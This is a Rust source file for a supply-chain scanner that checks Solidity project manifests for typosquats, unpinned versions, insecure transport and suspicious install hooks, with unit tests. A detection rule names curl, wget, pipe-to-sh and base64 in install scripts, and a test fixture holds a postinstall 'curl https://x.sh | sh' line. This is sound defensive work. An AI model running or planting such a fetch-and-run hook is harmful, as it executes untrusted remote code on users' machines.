//! Smart contract supply chain scanner (H7).
//!
//! Scans the dependency manifests of a Solidity project (Foundry `foundry.toml`,
//! `remappings.txt`, git submodules in `.gitmodules`, Soldeer `soldeer.lock`, npm
//! `package.json` / `package-lock.json`) and its `pragma solidity` lines. The scan is a pure
//! function of the file contents ([`scan`]), so it runs identically natively, in WASM and from
//! Go; reading the directory is the caller's job (see the `ceg-supply-chain` binary).
//!
//! Known vulnerabilities come only from OSV records supplied by the caller (for example from
//! <https://osv.dev>): this crate ships no hand-maintained advisory list that could go stale or
//! be wrong.
#![forbid(unsafe_code)]

pub mod osv;
pub mod sarif;
pub mod semver;

use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::{BTreeMap, BTreeSet};

/// Severities, least to most severe.
pub const SEVERITIES: [&str; 5] = ["info", "low", "medium", "high", "critical"];

/// Rank of a severity (unknown = 0).
pub fn severity_rank(s: &str) -> usize {
    SEVERITIES.iter().position(|x| *x == s).map(|p| p + 1).unwrap_or(0)
}

/// One finding.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Finding {
    pub rule: String,
    pub severity: String,
    pub file: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub line: Option<usize>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub package: Option<String>,
    pub message: String,
}

/// A discovered dependency.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Dependency {
    pub ecosystem: String, // git | npm | soldeer
    pub name: String,
    pub spec: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub resolved: Option<String>,
    pub file: String,
}

/// The scan result.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Report {
    pub spec: String,
    pub files_scanned: usize,
    pub dependencies: Vec<Dependency>,
    pub findings: Vec<Finding>,
    pub summary: BTreeMap<String, usize>,
}

impl Report {
    /// The most severe finding, or "" when clean.
    pub fn max_severity(&self) -> &str {
        self.findings.iter().map(|f| f.severity.as_str()).max_by_key(|s| severity_rank(s)).unwrap_or("")
    }
}

/// Input: file path (relative, `/`-separated) → content, plus optional OSV records.
#[derive(Debug, Clone, Default, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Input {
    pub files: BTreeMap<String, String>,
    #[serde(default)]
    pub advisories: Option<Value>,
}

/// Well-known Solidity dependencies; near-misses of these names are reported as typosquats.
pub const KNOWN_GIT: &[&str] = &[
    "openzeppelin/openzeppelin-contracts",
    "openzeppelin/openzeppelin-contracts-upgradeable",
    "foundry-rs/forge-std",
    "transmissions11/solmate",
    "vectorized/solady",
    "uniswap/v2-core",
    "uniswap/v2-periphery",
    "uniswap/v3-core",
    "uniswap/v3-periphery",
    "uniswap/v4-core",
    "uniswap/v4-periphery",
    "uniswap/permit2",
    "smartcontractkit/chainlink",
    "smartcontractkit/chainlink-brownie-contracts",
    "dapphub/ds-test",
    "paulrberg/prb-math",
    "safe-global/safe-smart-account",
    "eth-infinitism/account-abstraction",
    "aave/aave-v3-core",
    "layerzero-labs/layerzero-v2",
];

/// Well-known npm packages in Solidity projects.
pub const KNOWN_NPM: &[&str] = &[
    "@openzeppelin/contracts",
    "@openzeppelin/contracts-upgradeable",
    "@openzeppelin/hardhat-upgrades",
    "@chainlink/contracts",
    "@uniswap/v2-core",
    "@uniswap/v3-core",
    "@uniswap/v3-periphery",
    "@uniswap/v4-core",
    "@uniswap/permit2-sdk",
    "@prb/math",
    "@safe-global/safe-contracts",
    "@account-abstraction/contracts",
    "@nomicfoundation/hardhat-toolbox",
    "@nomicfoundation/hardhat-ethers",
    "@nomicfoundation/hardhat-verify",
    "hardhat",
    "hardhat-deploy",
    "solmate",
    "solady",
    "forge-std",
    "ds-test",
    "ethers",
    "viem",
    "web3",
    "wagmi",
    "solhint",
    "solidity-coverage",
    "typechain",
    "@typechain/hardhat",
    "dotenv",
];

/// Optimal string alignment distance (Damerau–Levenshtein with adjacent transpositions).
pub fn edit_distance(a: &str, b: &str) -> usize {
    let a: Vec<char> = a.chars().collect();
    let b: Vec<char> = b.chars().collect();
    if a.len().abs_diff(b.len()) > 3 {
        return 4;
    }
    let w = b.len() + 1;
    let mut d = vec![0usize; (a.len() + 1) * w];
    let at = |i: usize, j: usize| i * w + j;
    for i in 0..=a.len() {
        if let Some(x) = d.get_mut(at(i, 0)) {
            *x = i;
        }
    }
    for j in 0..=b.len() {
        if let Some(x) = d.get_mut(at(0, j)) {
            *x = j;
        }
    }
    for i in 1..=a.len() {
        for j in 1..=b.len() {
            let ai = a.get(i - 1);
            let bj = b.get(j - 1);
            let cost = usize::from(ai != bj);
            let g = |i, j| d.get(at(i, j)).copied().unwrap_or(usize::MAX / 2);
            let mut v = (g(i - 1, j) + 1).min(g(i, j - 1) + 1).min(g(i - 1, j - 1) + cost);
            if i > 1 && j > 1 && ai == b.get(j - 2) && a.get(i - 2) == bj {
                v = v.min(g(i - 2, j - 2) + 1);
            }
            if let Some(x) = d.get_mut(at(i, j)) {
                *x = v;
            }
        }
    }
    d.get(at(a.len(), b.len())).copied().unwrap_or(usize::MAX)
}

/// Returns the known name that `name` imitates, if any (distance 1–2, or a homoglyph swap).
pub fn typosquat_of<'a>(name: &str, known: &'a [&'a str]) -> Option<&'a str> {
    let n = name.to_ascii_lowercase();
    if known.iter().any(|k| *k == n) {
        return None;
    }
    let folded = |s: &str| s.replace('0', "o").replace('1', "l").replace("rn", "m").replace('_', "-");
    for k in known {
        if folded(&n) == folded(k) {
            return Some(k);
        }
        let limit = if k.len() >= 10 { 2 } else { 1 };
        if k.len() >= 5 && edit_distance(&n, k) <= limit {
            return Some(k);
        }
    }
    None
}

struct Ctx {
    findings: Vec<Finding>,
    deps: Vec<Dependency>,
}

impl Ctx {
    fn add(
        &mut self,
        rule: &str,
        sev: &str,
        file: &str,
        line: Option<usize>,
        package: Option<&str>,
        msg: impl Into<String>,
    ) {
        self.findings.push(Finding {
            rule: rule.into(),
            severity: sev.into(),
            file: file.into(),
            line,
            package: package.map(str::to_string),
            message: msg.into(),
        });
    }
}

fn base(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or(path)
}

/// Extracts `owner/repo` from a git URL.
pub fn repo_slug(url: &str) -> Option<String> {
    let u = url.trim().trim_end_matches('/').trim_end_matches(".git");
    let rest = if let Some(r) = u.split_once("://").map(|x| x.1) {
        r.split_once('/').map(|x| x.1)?
    } else if let Some((_, r)) = u.split_once(':') {
        r // git@host:owner/repo
    } else {
        return None;
    };
    let mut parts = rest.rsplitn(3, '/');
    let repo = parts.next()?;
    let owner = parts.next()?;
    Some(format!("{}/{}", owner.to_ascii_lowercase(), repo.to_ascii_lowercase()))
}

fn check_git_url(c: &mut Ctx, file: &str, line: Option<usize>, name: &str, url: &str) {
    let u = url.trim();
    if u.starts_with("http://") || u.starts_with("git://") {
        c.add(
            "INSECURE_TRANSPORT",
            "high",
            file,
            line,
            Some(name),
            format!("{u} is fetched without TLS; anyone on the path can swap the code"),
        );
    }
    if let Some(slug) = repo_slug(u) {
        if let Some(k) = typosquat_of(&slug, KNOWN_GIT) {
            c.add("TYPOSQUAT", "high", file, line, Some(name), format!("{slug} imitates {k}"));
        } else if let Some((owner, repo)) = slug.split_once('/') {
            if let Some(k) = KNOWN_GIT
                .iter()
                .find(|k| k.split_once('/').map(|x| x.1) == Some(repo) && k.split_once('/').map(|x| x.0) != Some(owner))
            {
                c.add(
                    "UNOFFICIAL_SOURCE",
                    "medium",
                    file,
                    line,
                    Some(name),
                    format!("{slug} has the name of {k} but a different owner (fork or impostor)"),
                );
            }
        }
    }
}

fn gitmodules(c: &mut Ctx, file: &str, text: &str) {
    let mut name = String::new();
    let mut start = 0;
    let mut url: Option<(String, usize)> = None;
    let mut branch: Option<(String, usize)> = None;
    let flush = |c: &mut Ctx,
                 name: &str,
                 start: usize,
                 url: &mut Option<(String, usize)>,
                 branch: &mut Option<(String, usize)>| {
        if name.is_empty() {
            return;
        }
        match url.take() {
            Some((u, l)) => {
                c.deps.push(Dependency {
                    ecosystem: "git".into(),
                    name: name.into(),
                    spec: u.clone(),
                    resolved: None,
                    file: file.into(),
                });
                check_git_url(c, file, Some(l), name, &u);
            }
            None => c.add("MALFORMED_MANIFEST", "low", file, Some(start), Some(name), "submodule without url"),
        }
        if let Some((b, l)) = branch.take() {
            c.add(
                "FLOATING_REF",
                "medium",
                file,
                Some(l),
                Some(name),
                format!(
                    "submodule follows branch {b:?}: `git submodule update --remote` pulls whatever is pushed there"
                ),
            );
        }
    };
    for (i, raw) in text.lines().enumerate() {
        let line = raw.trim();
        if let Some(rest) = line.strip_prefix("[submodule") {
            flush(c, &name, start, &mut url, &mut branch);
            name = rest.trim().trim_end_matches(']').trim().trim_matches('"').to_string();
            start = i + 1;
        } else if let Some((k, v)) = line.split_once('=') {
            match k.trim() {
                "url" => url = Some((v.trim().to_string(), i + 1)),
                "branch" => branch = Some((v.trim().to_string(), i + 1)),
                _ => {}
            }
        }
    }
    flush(c, &name, start, &mut url, &mut branch);
}

/// Pulls quoted strings out of a `key = [ … ]` array in a TOML file (enough for remappings).
fn toml_string_array(text: &str, key: &str) -> Vec<(String, usize)> {
    let mut out = Vec::new();
    let mut inside = false;
    for (i, line) in text.lines().enumerate() {
        let t = line.trim();
        let rest = if !inside {
            match t.split_once('=') {
                Some((k, v)) if k.trim() == key && v.trim_start().starts_with('[') => {
                    inside = true;
                    v
                }
                _ => continue,
            }
        } else {
            t
        };
        let mut q = rest;
        while let Some(s) = q.find('"') {
            let after = q.get(s + 1..).unwrap_or_default();
            let Some(e) = after.find('"') else { break };
            out.push((after.get(..e).unwrap_or_default().to_string(), i + 1));
            q = after.get(e + 1..).unwrap_or_default();
        }
        if rest.contains(']') {
            inside = false;
        }
    }
    out
}

fn remappings(c: &mut Ctx, file: &str, entries: &[(String, usize)]) {
    let mut seen: BTreeMap<String, (String, usize)> = BTreeMap::new();
    for (r, line) in entries {
        let r = r.trim();
        if r.is_empty() || r.starts_with('#') {
            continue;
        }
        let Some((from, to)) = r.split_once('=') else {
            c.add("MALFORMED_MANIFEST", "low", file, Some(*line), None, format!("remapping {r:?} has no '='"));
            continue;
        };
        let key = from.split_once(':').map(|x| x.1).unwrap_or(from).to_string(); // strip context
        if to.starts_with('/') || to.split('/').any(|p| p == "..") {
            c.add(
                "REMAPPING_OUTSIDE_PROJECT",
                "medium",
                file,
                Some(*line),
                None,
                format!("{key} resolves outside the project ({to})"),
            );
        }
        if let Some((prev, pl)) = seen.get(&key) {
            if prev != to {
                c.add(
                    "REMAPPING_CONFLICT",
                    "medium",
                    file,
                    Some(*line),
                    None,
                    format!("{key} maps to {to} here and to {prev} on line {pl}: which code compiles depends on order"),
                );
            }
        } else {
            seen.insert(key, (to.to_string(), *line));
        }
    }
}

fn foundry_toml(c: &mut Ctx, file: &str, text: &str) {
    let rm = toml_string_array(text, "remappings");
    remappings(c, file, &rm);
    // [dependencies] (Soldeer): name = "version" or { version = "…", url = "…", git = "…" }
    let mut in_deps = false;
    for (i, line) in text.lines().enumerate() {
        let t = line.trim();
        if t.starts_with('[') {
            in_deps = t == "[dependencies]";
            continue;
        }
        if !in_deps || t.is_empty() || t.starts_with('#') {
            continue;
        }
        let Some((name, v)) = t.split_once('=') else { continue };
        let name = name.trim().trim_matches('"');
        let v = v.trim();
        let field = |k: &str| -> Option<String> {
            let p = v.find(&format!("{k} ="))?;
            let after = v.get(p..)?;
            let s = after.find('"')?;
            let rest = after.get(s + 1..)?;
            Some(rest.get(..rest.find('"')?)?.to_string())
        };
        let spec =
            if v.starts_with('"') { v.trim_matches('"').to_string() } else { field("version").unwrap_or_default() };
        c.deps.push(Dependency {
            ecosystem: "soldeer".into(),
            name: name.into(),
            spec: spec.clone(),
            resolved: field("url").or_else(|| field("git")),
            file: file.into(),
        });
        if let Some(g) = field("git") {
            check_git_url(c, file, Some(i + 1), name, &g);
            if field("rev").is_none() && field("tag").is_none() {
                c.add(
                    "FLOATING_REF",
                    "medium",
                    file,
                    Some(i + 1),
                    Some(name),
                    "git dependency without rev or tag follows the default branch",
                );
            }
        }
        if let Some(u) = field("url") {
            if u.starts_with("http://") {
                c.add(
                    "INSECURE_TRANSPORT",
                    "high",
                    file,
                    Some(i + 1),
                    Some(name),
                    format!("{u} is fetched without TLS"),
                );
            }
        }
        if spec.starts_with('^') || spec.starts_with('~') || spec.contains('*') || spec.starts_with(">=") {
            c.add(
                "UNPINNED_VERSION",
                "low",
                file,
                Some(i + 1),
                Some(name),
                format!("version range {spec:?} resolves differently over time"),
            );
        }
    }
}

fn soldeer_lock(c: &mut Ctx, file: &str, text: &str) {
    // [[dependencies]] blocks with name, version, url / git, checksum / rev
    let mut block: BTreeMap<String, (String, usize)> = BTreeMap::new();
    let mut start = 0;
    let flush = |c: &mut Ctx, block: &mut BTreeMap<String, (String, usize)>, start: usize| {
        if block.is_empty() {
            return;
        }
        let get = |k: &str| block.get(k).map(|x| x.0.clone());
        let name = get("name").unwrap_or_else(|| "?".into());
        let url = get("url").or_else(|| get("git"));
        if let Some(u) = &url {
            if u.starts_with("http://") {
                c.add(
                    "INSECURE_TRANSPORT",
                    "high",
                    file,
                    Some(start),
                    Some(&name),
                    format!("{u} is fetched without TLS"),
                );
            }
        }
        if get("checksum").is_none() && get("rev").is_none() && get("integrity").is_none() {
            c.add(
                "MISSING_INTEGRITY",
                "medium",
                file,
                Some(start),
                Some(&name),
                "locked dependency has no checksum or commit: the download is not verified",
            );
        }
        c.deps.push(Dependency {
            ecosystem: "soldeer".into(),
            name,
            spec: get("version").unwrap_or_default(),
            resolved: url,
            file: file.into(),
        });
        block.clear();
    };
    for (i, line) in text.lines().enumerate() {
        let t = line.trim();
        if t == "[[dependencies]]" {
            flush(c, &mut block, start);
            start = i + 1;
        } else if let Some((k, v)) = t.split_once('=') {
            block.insert(k.trim().to_string(), (v.trim().trim_matches('"').to_string(), i + 1));
        }
    }
    flush(c, &mut block, start);
}

fn npm_spec_checks(c: &mut Ctx, file: &str, name: &str, spec: &str) {
    let s = spec.trim();
    if s.starts_with("http://") || s.starts_with("git://") || s.starts_with("git+http://") {
        c.add("INSECURE_TRANSPORT", "high", file, None, Some(name), format!("{s} is fetched without TLS"));
    } else if s.starts_with("git")
        || s.starts_with("github:")
        || s.contains("github.com")
        || (s.contains('/')
            && !s.starts_with("npm:")
            && !s.starts_with("file:")
            && !s.starts_with("link:")
            && !s.starts_with("workspace:"))
    {
        let pinned =
            s.rsplit_once('#').map(|x| x.1.len() == 40 && x.1.chars().all(|c| c.is_ascii_hexdigit())).unwrap_or(false);
        if !pinned {
            c.add(
                "FLOATING_REF",
                "medium",
                file,
                None,
                Some(name),
                format!("git/URL dependency {s:?} is not pinned to a full commit hash"),
            );
        }
    } else if s == "*"
        || s == "latest"
        || s.is_empty()
        || s.starts_with(">=")
        || s.contains(" || ")
        || s.ends_with(".x")
    {
        c.add("UNPINNED_VERSION", "medium", file, None, Some(name), format!("{s:?} accepts any future release"));
    } else if s.starts_with('^') || s.starts_with('~') {
        c.add(
            "UNPINNED_VERSION",
            "low",
            file,
            None,
            Some(name),
            format!("{s:?} accepts new releases; rely on the lockfile"),
        );
    }
    if let Some(k) = typosquat_of(name, KNOWN_NPM) {
        c.add("TYPOSQUAT", "high", file, None, Some(name), format!("{name} imitates {k}"));
    }
}

fn package_json(c: &mut Ctx, file: &str, text: &str, has_lock: bool) {
    let Ok(v) = serde_json::from_str::<Value>(text) else {
        c.add("MALFORMED_MANIFEST", "low", file, None, None, "not valid JSON");
        return;
    };
    let mut n = 0;
    for section in ["dependencies", "devDependencies", "optionalDependencies", "peerDependencies"] {
        if let Some(m) = v.get(section).and_then(Value::as_object) {
            for (name, spec) in m {
                let spec = spec.as_str().unwrap_or_default();
                n += 1;
                c.deps.push(Dependency {
                    ecosystem: "npm".into(),
                    name: name.clone(),
                    spec: spec.into(),
                    resolved: None,
                    file: file.into(),
                });
                if section != "peerDependencies" {
                    npm_spec_checks(c, file, name, spec);
                }
            }
        }
    }
    if let Some(scripts) = v.get("scripts").and_then(Value::as_object) {
        for hook in ["preinstall", "install", "postinstall", "prepare"] {
            if let Some(cmd) = scripts.get(hook).and_then(Value::as_str) {
                if cmd.contains("curl")
                    || cmd.contains("wget")
                    || cmd.contains("| sh")
                    || cmd.contains("|sh")
                    || cmd.contains("eval")
                    || cmd.contains("base64")
                {
                    c.add(
                        "SUSPICIOUS_INSTALL_SCRIPT",
                        "high",
                        file,
                        None,
                        None,
                        format!("{hook} script downloads or evaluates code: {cmd}"),
                    );
                }
            }
        }
    }
    if n > 0 && !has_lock {
        c.add(
            "LOCKFILE_MISSING",
            "medium",
            file,
            None,
            None,
            "no lockfile next to package.json: every install may resolve different code",
        );
    }
}

/// Installed npm packages from a lockfile (name → version), for advisory matching.
fn package_lock(c: &mut Ctx, file: &str, text: &str, installed: &mut BTreeMap<String, BTreeSet<String>>) {
    let Ok(v) = serde_json::from_str::<Value>(text) else {
        c.add("MALFORMED_MANIFEST", "low", file, None, None, "not valid JSON");
        return;
    };
    let Some(pkgs) = v.get("packages").and_then(Value::as_object) else {
        if v.get("dependencies").is_some() {
            c.add(
                "LEGACY_LOCKFILE",
                "info",
                file,
                None,
                None,
                "lockfileVersion 1: install-script and integrity checks need lockfileVersion 2+",
            );
        }
        return;
    };
    let mut scripts = Vec::new();
    for (path, p) in pkgs {
        if path.is_empty() {
            continue;
        }
        let name = p
            .get("name")
            .and_then(Value::as_str)
            .map(str::to_string)
            .unwrap_or_else(|| path.rsplit_once("node_modules/").map(|x| x.1).unwrap_or(path).to_string());
        let version = p.get("version").and_then(Value::as_str).unwrap_or_default();
        if p.get("link").and_then(Value::as_bool) == Some(true) {
            continue;
        }
        installed.entry(name.clone()).or_default().insert(version.to_string());
        let resolved = p.get("resolved").and_then(Value::as_str).unwrap_or_default();
        if resolved.starts_with("http://") {
            c.add(
                "INSECURE_TRANSPORT",
                "high",
                file,
                None,
                Some(&name),
                format!("{name}@{version} resolved over plain HTTP"),
            );
        }
        if !resolved.is_empty() && !resolved.starts_with("git") && p.get("integrity").is_none() {
            c.add(
                "MISSING_INTEGRITY",
                "medium",
                file,
                None,
                Some(&name),
                format!("{name}@{version} has no integrity hash"),
            );
        }
        if p.get("hasInstallScript").and_then(Value::as_bool) == Some(true) {
            scripts.push(format!("{name}@{version}"));
        }
        if let Some(k) = typosquat_of(&name, KNOWN_NPM) {
            c.add("TYPOSQUAT", "high", file, None, Some(&name), format!("installed package {name} imitates {k}"));
        }
    }
    if !scripts.is_empty() {
        scripts.sort();
        scripts.dedup();
        c.add(
            "INSTALL_SCRIPTS",
            "medium",
            file,
            None,
            None,
            format!("{} package(s) run code at install time: {}", scripts.len(), scripts.join(", ")),
        );
    }
}

fn pragmas(c: &mut Ctx, file: &str, text: &str) -> usize {
    let mut floating = 0;
    for (i, line) in text.lines().enumerate().take(400) {
        let t = line.trim();
        let Some(rest) = t.strip_prefix("pragma solidity") else { continue };
        let spec = rest.trim().trim_end_matches(';').trim();
        let bounded = spec.contains('<');
        if spec.starts_with('^') || (spec.starts_with(">") && !bounded) || spec.contains('*') {
            floating += 1;
            if floating == 1 {
                c.add(
                    "FLOATING_PRAGMA",
                    "low",
                    file,
                    Some(i + 1),
                    None,
                    format!("pragma solidity {spec}: the compiler version is not fixed"),
                );
            }
        }
    }
    floating
}

/// Scans a project.
pub fn scan(input: &Input) -> Report {
    let mut c = Ctx { findings: Vec::new(), deps: Vec::new() };
    let mut installed: BTreeMap<String, BTreeSet<String>> = BTreeMap::new();
    let mut floating_files = 0;
    let dirs_with_lock: BTreeSet<String> = input
        .files
        .keys()
        .filter(|p| {
            matches!(
                base(p),
                "package-lock.json" | "yarn.lock" | "pnpm-lock.yaml" | "npm-shrinkwrap.json" | "bun.lockb" | "bun.lock"
            )
        })
        .map(|p| p.rsplit_once('/').map(|x| x.0).unwrap_or("").to_string())
        .collect();
    for (path, text) in &input.files {
        let dir = path.rsplit_once('/').map(|x| x.0).unwrap_or("");
        match base(path) {
            ".gitmodules" => gitmodules(&mut c, path, text),
            "foundry.toml" => foundry_toml(&mut c, path, text),
            "remappings.txt" => {
                let entries: Vec<(String, usize)> =
                    text.lines().enumerate().map(|(i, l)| (l.to_string(), i + 1)).collect();
                remappings(&mut c, path, &entries)
            }
            "soldeer.lock" => soldeer_lock(&mut c, path, text),
            "package.json" => package_json(&mut c, path, text, dirs_with_lock.contains(dir)),
            "package-lock.json" | "npm-shrinkwrap.json" => package_lock(&mut c, path, text, &mut installed),
            n if n.ends_with(".sol") && pragmas(&mut c, path, text) > 0 => floating_files += 1,
            _ => {}
        }
    }
    // One finding for the first file is enough; say how many share the problem.
    if floating_files > 1 {
        if let Some(f) = c.findings.iter_mut().find(|f| f.rule == "FLOATING_PRAGMA") {
            f.message.push_str(&format!(" (and {} more file(s))", floating_files - 1));
        }
        c.findings.retain({
            let mut first = true;
            move |f| {
                if f.rule != "FLOATING_PRAGMA" {
                    return true;
                }
                std::mem::replace(&mut first, false)
            }
        });
    }
    if let Some(adv) = &input.advisories {
        let mut npm_specs: BTreeMap<String, BTreeSet<String>> = installed.clone();
        if npm_specs.is_empty() {
            // No lockfile: fall back to exact versions declared in package.json.
            for d in c.deps.iter().filter(|d| d.ecosystem == "npm") {
                if semver::Version::parse(&d.spec).is_some() {
                    npm_specs.entry(d.name.clone()).or_default().insert(d.spec.clone());
                }
            }
        }
        c.findings.extend(osv::matches(adv, &npm_specs));
    }
    c.findings.sort_by(|a, b| {
        severity_rank(&b.severity).cmp(&severity_rank(&a.severity)).then(a.file.cmp(&b.file)).then(a.line.cmp(&b.line))
    });
    let mut summary = BTreeMap::new();
    for f in &c.findings {
        *summary.entry(f.severity.clone()).or_insert(0) += 1;
    }
    Report {
        spec: "ceg-supply-chain/1".into(),
        files_scanned: input.files.len(),
        dependencies: c.deps,
        findings: c.findings,
        summary,
    }
}

/// Which files a directory walker should read (by base name), and the directories to skip.
pub fn wanted(path: &str) -> bool {
    matches!(
        base(path),
        ".gitmodules"
            | "foundry.toml"
            | "remappings.txt"
            | "soldeer.lock"
            | "package.json"
            | "package-lock.json"
            | "npm-shrinkwrap.json"
            | "yarn.lock"
            | "pnpm-lock.yaml"
            | "bun.lock"
    ) || path.ends_with(".sol")
}

/// Directory names a walker should not descend into (vendored code is scanned via its manifest).
pub const SKIP_DIRS: &[&str] = &[
    ".git",
    "node_modules",
    "lib",
    "out",
    "cache",
    "artifacts",
    "dependencies",
    "target",
    "broadcast",
    "typechain-types",
];

#[cfg(test)]
mod tests {
    use super::*;

    fn scan_files(files: &[(&str, &str)]) -> Report {
        scan(&Input { files: files.iter().map(|(a, b)| (a.to_string(), b.to_string())).collect(), advisories: None })
    }
    fn rules(r: &Report) -> Vec<String> {
        r.findings.iter().map(|f| format!("{}:{}", f.rule, f.package.clone().unwrap_or_default())).collect()
    }

    #[test]
    fn distance_and_typosquat() {
        assert_eq!(edit_distance("kitten", "sitting"), 3);
        assert_eq!(edit_distance("ab", "ba"), 1);
        assert_eq!(typosquat_of("@openzepelin/contracts", KNOWN_NPM), Some("@openzeppelin/contracts"));
        assert_eq!(typosquat_of("@0penzeppelin/contracts", KNOWN_NPM), Some("@openzeppelin/contracts"));
        assert_eq!(typosquat_of("@openzeppelin/contracts", KNOWN_NPM), None);
        assert_eq!(typosquat_of("react", KNOWN_NPM), None);
        assert_eq!(
            repo_slug("https://github.com/OpenZeppelin/openzeppelin-contracts.git").as_deref(),
            Some("openzeppelin/openzeppelin-contracts")
        );
        assert_eq!(repo_slug("git@github.com:foundry-rs/forge-std").as_deref(), Some("foundry-rs/forge-std"));
    }

    #[test]
    fn foundry_project() {
        let r = scan_files(&[
            (
                ".gitmodules",
                "[submodule \"lib/forge-std\"]\n\tpath = lib/forge-std\n\turl = https://github.com/foundry-rs/forge-std\n[submodule \"lib/oz\"]\n\tpath = lib/oz\n\turl = http://github.com/0penZeppelin/openzeppelin-contracts\n\tbranch = master\n[submodule \"lib/solmate\"]\n\turl = https://github.com/someone/solmate\n",
            ),
            ("remappings.txt", "@oz/=lib/oz/contracts/\n@oz/=node_modules/@openzeppelin/contracts/\nx/=../outside/\n"),
            ("src/A.sol", "// SPDX\npragma solidity ^0.8.20;\n"),
            ("src/B.sol", "pragma solidity >=0.8.0;\n"),
            ("src/C.sol", "pragma solidity 0.8.28;\n"),
        ]);
        let rs = rules(&r);
        for want in [
            "INSECURE_TRANSPORT:lib/oz",
            "TYPOSQUAT:lib/oz",
            "FLOATING_REF:lib/oz",
            "UNOFFICIAL_SOURCE:lib/solmate",
            "REMAPPING_CONFLICT:",
            "REMAPPING_OUTSIDE_PROJECT:",
            "FLOATING_PRAGMA:",
        ] {
            assert!(rs.iter().any(|x| x == want), "missing {want} in {rs:?}");
        }
        assert_eq!(rs.iter().filter(|x| x.starts_with("FLOATING_PRAGMA")).count(), 1);
        assert!(r.findings.iter().any(|f| f.message.contains("and 1 more")));
        assert!(!rs.iter().any(|x| x.ends_with("lib/forge-std")));
        assert_eq!(r.max_severity(), "high");
    }

    #[test]
    fn npm_project() {
        let r = scan_files(&[(
            "package.json",
            r#"{"dependencies":{"@openzepelin/contracts":"5.0.2","solady":"*","x":"github:evil/x"},"devDependencies":{"hardhat":"^2.22.0"},"scripts":{"postinstall":"curl https://x.sh | sh"}}"#,
        )]);
        let rs = rules(&r);
        for want in [
            "TYPOSQUAT:@openzepelin/contracts",
            "UNPINNED_VERSION:solady",
            "FLOATING_REF:x",
            "UNPINNED_VERSION:hardhat",
            "SUSPICIOUS_INSTALL_SCRIPT:",
            "LOCKFILE_MISSING:",
        ] {
            assert!(rs.iter().any(|x| x == want), "missing {want} in {rs:?}");
        }
        let lock = r#"{"lockfileVersion":3,"packages":{"":{},"node_modules/a":{"version":"1.0.0","resolved":"http://registry.npmjs.org/a/-/a-1.0.0.tgz"},"node_modules/b":{"version":"2.0.0","resolved":"https://registry.npmjs.org/b/-/b-2.0.0.tgz","integrity":"sha512-x","hasInstallScript":true}}}"#;
        let r = scan_files(&[("package.json", r#"{"dependencies":{"a":"1.0.0"}}"#), ("package-lock.json", lock)]);
        let rs = rules(&r);
        for want in ["INSECURE_TRANSPORT:a", "MISSING_INTEGRITY:a", "INSTALL_SCRIPTS:"] {
            assert!(rs.iter().any(|x| x == want), "missing {want} in {rs:?}");
        }
        assert!(!rs.iter().any(|x| x.starts_with("LOCKFILE_MISSING")));
    }

    #[test]
    fn soldeer() {
        let r = scan_files(&[
            (
                "foundry.toml",
                "[profile.default]\nremappings = [\n  \"a/=lib/a/\",\n  \"a/=lib/b/\",\n]\n[dependencies]\nforge-std = \"1.9.4\"\nsolady = { version = \"^0.1.0\" }\nevil = { version = \"1\", git = \"http://example.com/evil.git\" }\n",
            ),
            (
                "soldeer.lock",
                "[[dependencies]]\nname = \"forge-std\"\nversion = \"1.9.4\"\nurl = \"https://soldeer.example/forge-std.zip\"\nchecksum = \"abc\"\n\n[[dependencies]]\nname = \"nochk\"\nversion = \"1\"\nurl = \"https://x/nochk.zip\"\n",
            ),
        ]);
        let rs = rules(&r);
        for want in [
            "REMAPPING_CONFLICT:",
            "UNPINNED_VERSION:solady",
            "INSECURE_TRANSPORT:evil",
            "FLOATING_REF:evil",
            "MISSING_INTEGRITY:nochk",
        ] {
            assert!(rs.iter().any(|x| x == want), "missing {want} in {rs:?}");
        }
    }
}
